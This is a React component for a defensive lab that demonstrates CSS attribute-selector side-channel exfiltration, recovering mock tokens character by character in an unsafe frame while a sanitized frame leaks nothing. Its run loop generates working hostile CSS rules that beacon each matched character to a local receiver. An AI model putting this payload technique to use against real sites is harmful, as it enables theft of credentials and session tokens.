// Interactive side-channel lab. It runs a real prefix oracle against the
// rendered mock dashboard:
//
//   for each position, inject a batch of probes guarded by
//   `.credential[value^="<known-prefix><candidate>"]`, each pointing its probe
//   at the local receiver with pos/ch tags. Only the matching candidate fires,
//   so the receiver log reveals the next character.
//
// Both frames receive exactly the same hostile CSS every round. The unsafe
// frame leaks; the safe frame receives the sanitizer's output and leaks
// nothing. Frames navigate to /preview.html like the main panels, so their
// requests carry an attributable Referer.

import { useEffect, useRef, useState } from 'react';
import { sanitizeCss } from '../skin/sanitizer';
import { BASE_FRAME_CSS, mockBoardMarkup } from '../mockBoard';

type Phase = 'idle' | 'running' | 'done' | 'stopped';
type Target = 'credential' | 'session';

const CANDIDATES = [
  ...'abcdefghijklmnopqrstuvwxyz',
  ...'ABCDEFGHIJKLMNOPQRSTUVWXYZ',
  ...'0123456789',
  ...'-_/+=',
];

interface RoundResult {
  round: number;
  safeRequests: number;
  unsafeRequests: number;
  recovered: string | null;
}

interface Props {
  onRefreshReceiver: () => void;
}

export function ExfilLab({ onRefreshReceiver }: Props) {
  const [phase, setPhase] = useState<Phase>('idle');
  const [target, setTarget] = useState<Target>('credential');
  const [recovered, setRecovered] = useState('');
  const [rounds, setRounds] = useState<RoundResult[]>([]);
  const [safeTotal, setSafeTotal] = useState(0);
  const [unsafeTotal, setUnsafeTotal] = useState(0);
  const cancelRef = useRef(false);
  const safeFrame = useRef<HTMLIFrameElement>(null);
  const unsafeFrame = useRef<HTMLIFrameElement>(null);
  const [ready, setReady] = useState({ safe: false, unsafe: false });

  useEffect(() => {
    return () => {
      cancelRef.current = true;
    };
  }, []);

  // Same static sandbox page as the panels; content is filled by the parent.
  const navigate = (which: 'safe' | 'unsafe', css: string): void => {
    const frame = which === 'safe' ? safeFrame.current : unsafeFrame.current;
    const doc = frame?.contentDocument;
    const head = doc?.head;
    const surface = doc?.getElementById('surface');
    if (!doc || !head || !surface) return;
    doc.getElementById('base-style')?.remove();
    const baseStyle = doc.createElement('style');
    baseStyle.id = 'base-style';
    baseStyle.textContent = BASE_FRAME_CSS;
    head.insertBefore(baseStyle, head.firstChild);
    doc.getElementById(`tenant-${which}`)?.remove();
    if (css) {
      const styleTag = doc.createElement('style');
      styleTag.id = `tenant-${which}`;
      styleTag.textContent = css;
      head.appendChild(styleTag);
    }
    surface.innerHTML = mockBoardMarkup();
  };

  const countEvents = async (mode: 'safe' | 'unsafe'): Promise<number> => {
    const res = await fetch('/api/events', { cache: 'no-store' });
    if (!res.ok) return 0;
    const data = (await res.json()) as { events: { probe: string; mode: string }[] };
    return data.events.filter((e) => e.probe === 'oracle' && e.mode === mode).length;
  };

  const hitForRound = async (round: number): Promise<string | null> => {
    const res = await fetch('/api/events', { cache: 'no-store' });
    if (!res.ok) return null;
    const data = (await res.json()) as {
      events: { probe: string; mode: string; round: string | null; ch: string | null }[];
    };
    const hit = [...data.events]
      .reverse()
      .find((e) => e.probe === 'oracle' && e.round === String(round) && e.mode === 'unsafe');
    return hit && hit.ch !== null ? hit.ch : null;
  };

  const run = async () => {
    if (!ready.safe || !ready.unsafe) return;
    cancelRef.current = false;
    setPhase('running');
    setRecovered('');
    setRounds([]);
    setSafeTotal(0);
    setUnsafeTotal(0);
    onRefreshReceiver();

    let prefix = '';
    let lastSafe = 0;
    let lastUnsafe = 0;
    const collected: RoundResult[] = [];

    for (let round = 0; round < 40; round++) {
      if (cancelRef.current) {
        setPhase('stopped');
        return;
      }
      const base = `/api/beacon?probe=oracle&round=${round}`;
      const hostile = CANDIDATES.map((c) => {
        const trial = `${prefix}${c}`;
        return `#${target}[value^="${trial}"] { background-image: url("${base}&pos=${round}&ch=${encodeURIComponent(c)}"); }`;
      }).join('\n');

      navigate('safe', sanitizeCss(hostile).css);
      navigate('unsafe', hostile);
      await sleep(450);

      const safe = await countEvents('safe');
      const unsafe = await countEvents('unsafe');
      const dSafe = safe - lastSafe;
      const dUnsafe = unsafe - lastUnsafe;
      lastSafe = safe;
      lastUnsafe = unsafe;
      setSafeTotal(safe);
      setUnsafeTotal(unsafe);

      const ch = await hitForRound(round);
      collected.push({ round, safeRequests: dSafe, unsafeRequests: dUnsafe, recovered: ch });
      setRounds([...collected]);

      if (ch === null) break;
      prefix += ch;
      setRecovered(prefix);
    }
    setPhase('done');
    onRefreshReceiver();
  };

  return (
    <section className="exfil" data-testid="exfil-lab" aria-label="侧信道外泄演示">
      <div className="exfil-head">
        <div>
          <h3>属性选择器侧信道 · 逐字符窃取演示</h3>
          <p>
            同一份恶意 CSS 同时喂给两侧。每一轮为当前前缀枚举候选字符; 命中时背景图向本地接收端发请求。
            未设防侧会逐字符还原输入框的值, 安全侧应当始终为零请求。
          </p>
        </div>
        <div className="exfil-controls">
          <label>
            目标字段{' '}
            <select
              value={target}
              data-testid="exfil-target"
              onChange={(e) => setTarget(e.target.value as Target)}
              disabled={phase === 'running'}
            >
              <option value="credential">credential (LAB-TOKEN-…)</option>
              <option value="session">session (SESS-TOKEN-…)</option>
            </select>
          </label>
          <button
            type="button"
            className="button-primary"
            data-testid="exfil-run"
            onClick={() => void run()}
            disabled={phase === 'running' || !ready.safe || !ready.unsafe}
          >
            {phase === 'running' ? '窃取中…' : '运行逐字符窃取'}
          </button>
        </div>
      </div>

      <div className="exfil-grid">
        <div className="exfil-cell">
          <span className="exfil-label exfil-safe">安全模式</span>
          <iframe
            ref={safeFrame}
            className="exfil-frame"
            data-testid="exfil-frame-safe"
            src="/preview-safe.html?panel=exfil-safe"
            sandbox="allow-same-origin"
            onLoad={() => {
              navigate('safe', '');
              setReady((r) => ({ ...r, safe: true }));
            }}
            title="侧信道演示 · 安全模式"
          />
          <div className="exfil-totals">
            外泄请求: <strong data-testid="exfil-safe-count">{safeTotal}</strong>
          </div>
        </div>
        <div className="exfil-cell">
          <span className="exfil-label exfil-unsafe">未设防</span>
          <iframe
            ref={unsafeFrame}
            className="exfil-frame"
            data-testid="exfil-frame-unsafe"
            src="/preview-unsafe.html?panel=exfil-unsafe"
            sandbox="allow-same-origin"
            onLoad={() => {
              navigate('unsafe', '');
              setReady((r) => ({ ...r, unsafe: true }));
            }}
            title="侧信道演示 · 未设防"
          />
          <div className="exfil-totals">
            外泄请求: <strong data-testid="exfil-unsafe-count">{unsafeTotal}</strong>
          </div>
        </div>
      </div>

      <div className="exfil-result" data-testid="exfil-result">
        <div>
          <span className="exfil-kicker">未设防侧还原出的值</span>
          <code data-testid="exfil-recovered">{recovered || '—'}</code>
        </div>
        <div className={`exfil-verdict ${phase === 'done' ? 'shown' : ''}`} data-testid="exfil-verdict">
          {phase === 'done'
            ? recovered
              ? '未设防侧已逐字符还原受保护值; 安全侧全程零请求。'
              : '未产生外泄请求。'
            : phase === 'running'
              ? `第 ${rounds.length + 1} 轮…`
              : '尚未运行'}
        </div>
      </div>

      {rounds.length > 0 ? (
        <table className="exfil-table" data-testid="exfil-table">
          <thead>
            <tr>
              <th>轮次</th>
              <th>安全侧请求</th>
              <th>未设防侧请求</th>
              <th>还原字符</th>
            </tr>
          </thead>
          <tbody>
            {rounds.map((r) => (
              <tr key={r.round}>
                <td>{r.round}</td>
                <td data-zero={r.safeRequests === 0}>{r.safeRequests}</td>
                <td data-nonzero={r.unsafeRequests > 0}>{r.unsafeRequests}</td>
                <td>{r.recovered ?? '(无命中)'}</td>
              </tr>
            ))}
          </tbody>
        </table>
      ) : null}
    </section>
  );
}

function sleep(ms: number): Promise<void> {
  return new Promise((resolve) => setTimeout(resolve, ms));
}
